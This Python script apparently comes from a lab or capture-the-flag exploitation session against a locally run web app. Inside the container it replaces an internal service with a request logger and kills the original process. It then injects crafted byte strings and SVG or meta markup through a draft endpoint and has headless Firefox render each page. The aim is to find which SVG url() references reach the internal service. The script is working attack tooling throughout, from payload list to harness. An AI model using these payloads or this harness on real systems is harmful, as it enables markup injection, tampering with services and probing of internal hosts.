#!/usr/bin/env python3
from __future__ import annotations

import json
import os
import shlex
import struct
import subprocess
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
BASE = f"http://127.0.0.1:{os.environ.get('APP_PORT', '28080')}"
CONTAINER = "xdd-codex08-local"
LOG_PATH = "/tmp/codex45_private_hits.log"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def run(cmd: list[str], **kwargs) -> subprocess.CompletedProcess[str]:
    env = dict(os.environ)
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env, **kwargs)


def docker_exec(script: str, timeout: int = 30) -> subprocess.CompletedProcess[str]:
    return run(["docker", "exec", CONTAINER, "bash", "-lc", script], timeout=timeout)


def ensure_stack() -> None:
    ps = run(["docker", "ps", "--filter", f"name=^{CONTAINER}$", "--format", "{{.Names}}"], timeout=10)
    if CONTAINER in ps.stdout.splitlines():
        return
    env = dict(os.environ)
    env["APP_PORT"] = os.environ.get("APP_PORT", "28080")
    env["REVIEW_PORT"] = os.environ.get("REVIEW_PORT", "28081")
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    p = subprocess.run(["bash", str(ROOT / "02_build_run_local_stack.sh")], cwd=ROOT, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env, timeout=180)
    if p.returncode != 0:
        raise RuntimeError(f"stack failed\n{p.stdout[-4000:]}\n{p.stderr[-4000:]}")


def install_private_logger() -> None:
    logger_py = r"""from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
LOG = "/tmp/codex45_private_hits.log"
class H(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args): pass
    def do_GET(self):
        with open(LOG, "a") as f:
            f.write(f"{self.command} {self.path} Origin={self.headers.get('Origin','')} Dest={self.headers.get('Sec-Fetch-Dest','')} Mode={self.headers.get('Sec-Fetch-Mode','')}\n")
        body = b"<svg xmlns='http://www.w3.org/2000/svg'><filter id='f'><feFlood flood-color='red'/></filter><mask id='m'><rect width='100%' height='100%' fill='white'/></mask><linearGradient id='g'><stop offset='0%' stop-color='red'/></linearGradient></svg>"
        self.send_response(200)
        self.send_header("Access-Control-Allow-Origin", self.headers.get("Origin", "*"))
        self.send_header("Content-Type", "image/svg+xml")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)
ThreadingHTTPServer(("127.0.0.1", 9100), H).serve_forever()
"""
    cmd = (
        "cat > /opt/private_service/service.py <<'EOF_C45'\n"
        + logger_py
        + "\nEOF_C45\n"
        f": > {shlex.quote(LOG_PATH)}\n"
        "python3 - <<'PY'\n"
        "import os, signal\n"
        "for pid in os.listdir('/proc'):\n"
        "    if not pid.isdigit() or int(pid) == os.getpid():\n"
        "        continue\n"
        "    try:\n"
        "        cmd = open(f'/proc/{pid}/cmdline', 'rb').read().replace(b'\\0', b' ')\n"
        "    except OSError:\n"
        "        continue\n"
        "    if b'python3 /opt/private_service/service.py' in cmd:\n"
        "        os.kill(int(pid), signal.SIGTERM)\n"
        "PY\n"
        "for i in $(seq 1 25); do python3 -c \"import socket; s=socket.socket(); s.settimeout(0.1); s.connect(('127.0.0.1',9100))\" >/dev/null 2>&1 || break; sleep 0.1; done\n"
        "nohup python3 /opt/private_service/service.py >/tmp/codex45_private_logger.out 2>/tmp/codex45_private_logger.err &\n"
        "for i in $(seq 1 50); do python3 -c \"import socket; s=socket.socket(); s.settimeout(0.2); s.connect(('127.0.0.1',9100)); s.close()\" && exit 0 || true; sleep 0.2; done\n"
        "cat /tmp/codex45_private_logger.err 2>/dev/null || true\n"
        "exit 1\n"
    )
    p = docker_exec(cmd, timeout=15)
    if p.returncode == 0:
        return
    for _ in range(20):
        check = docker_exec("python3 - <<'PY'\nimport socket\ns=socket.socket(); s.settimeout(1); s.connect(('127.0.0.1', 9100)); s.close()\nPY", timeout=3)
        if check.returncode == 0:
            return
    raise RuntimeError(f"private logger install failed stdout={p.stdout!r} stderr={p.stderr!r}")


def clear_hits() -> None:
    docker_exec(f": > {shlex.quote(LOG_PATH)}")


def read_hits() -> list[str]:
    p = docker_exec(f"cat {shlex.quote(LOG_PATH)} || true")
    return [line for line in p.stdout.splitlines() if line.strip()]


def req(path: str, data: bytes | None = None, headers: dict[str, str] | None = None):
    request = urllib.request.Request(BASE + path, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=10) as res:
            return res.status, dict(res.headers), res.read(1_000_000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(1_000_000)


def raw_name() -> bytes:
    return b"''''" + struct.pack("<H", 0x1800)


def create_raw_note(markup: str, label: str) -> str:
    body = b"&".join([
        b"name=" + urllib.parse.quote_from_bytes(raw_name()).encode(),
        b"memo=",
        b"slot=codex45-" + urllib.parse.quote(label).encode(),
    ])
    status, headers, body_bytes = req("/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed {label}: {status} {loc!r} {body_bytes[:200]!r}")
    return loc + "&" + urllib.parse.urlencode({"carry": markup})


def run_firefox(path: str, timeout: int = 5) -> dict[str, object]:
    url = "http://127.0.0.1:8080" + path
    cmd = f"""
set -euo pipefail
profile="$(mktemp -d /tmp/codex45-svgref.XXXXXX)"
timeout {timeout}s firefox-esr --headless --new-instance --no-remote --profile "$profile" \
  --screenshot /tmp/codex45_svgref.png {shlex.quote(url)} \
  >/tmp/codex45_svgref.out 2>/tmp/codex45_svgref.err || true
sleep 0.4
cat /tmp/codex45_svgref.out /tmp/codex45_svgref.err || true
rm -rf "$profile"
"""
    p = docker_exec(cmd, timeout=timeout + 6)
    return {"returncode": p.returncode, "tail": (p.stdout + p.stderr)[-800:]}


def cases() -> list[tuple[str, str]]:
    base = "http://127.0.0.1:9100/archive/receipt"
    url_f = base + "?case=filter#f"
    url_m = base + "?case=mask#m"
    url_g = base + "?case=paint#g"
    return [
        ("attr-filter", f'<svg width="40" height="40"><rect width="40" height="40" filter="url({url_f})"/></svg>'),
        ("attr-mask", f'<svg width="40" height="40"><rect width="40" height="40" mask="url({url_m})"/></svg>'),
        ("attr-clip-path", f'<svg width="40" height="40"><rect width="40" height="40" clip-path="url({base}?case=clip#c)"/></svg>'),
        ("attr-fill", f'<svg width="40" height="40"><rect width="40" height="40" fill="url({url_g})"/></svg>'),
        ("attr-stroke", f'<svg width="40" height="40"><rect width="40" height="40" stroke="url({url_g})" fill="none"/></svg>'),
        ("attr-marker-mid", f'<svg width="40" height="40"><path marker-mid="url({base}?case=mark#m)" d="M0,0L20,20L40,0"/></svg>'),
        ("attr-css-filter", f'<svg width="40" height="40"><rect width="40" height="40" style="filter:url({url_f})"/></svg>'),
        ("svg-style-import", f'<svg><style>@import url("{base}?case=style-import"); rect{{fill:red}}</style><rect width="10" height="10"/></svg>'),
        ("font-face-uri", f'<svg><defs><font-face><font-face-src><font-face-uri href="{base}?case=font-face-uri"/></font-face-src></font-face></defs><text>t</text></svg>'),
        ("altglyph-href", f'<svg><text><altGlyph href="{base}?case=altglyph">x</altGlyph></text></svg>'),
        ("glyphref-href", f'<svg><glyphRef href="{base}?case=glyphref"/></svg>'),
        ("color-profile", f'<svg><color-profile name="x" href="{base}?case=color-profile"/></svg>'),
        ("meta-http-link-preload", f'<meta http-equiv="Link" content="<{base}>; rel=preload; as=fetch; crossorigin">'),
        ("meta-http-link-style", f'<meta http-equiv="Link" content="<{base}?case=meta-style>; rel=stylesheet">'),
    ]


def main() -> int:
    ensure_stack()
    install_private_logger()
    results = []
    for label, markup in cases():
        clear_hits()
        loc = create_raw_note(markup, label)
        ff = run_firefox(loc)
        results.append({"label": label, "location": loc, "hits": read_hits(), "firefox": ff})
    report = {
        "base": BASE,
        "results": results,
        "hit_labels": [r["label"] for r in results if r["hits"]],
    }
    (ROOT / "45_svg_url_reference_fuzzer.json").write_text(json.dumps(report, indent=2, sort_keys=True))
    lines = ["# svg url reference fuzzer", f"base={BASE}"]
    for row in results:
        lines.append(f"{row['label']}: hits={row['hits']}")
    lines.append("hit_labels=" + json.dumps(report["hit_labels"]))
    (ROOT / "45_svg_url_reference_fuzzer.out").write_text("\n".join(lines) + "\n")
    print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
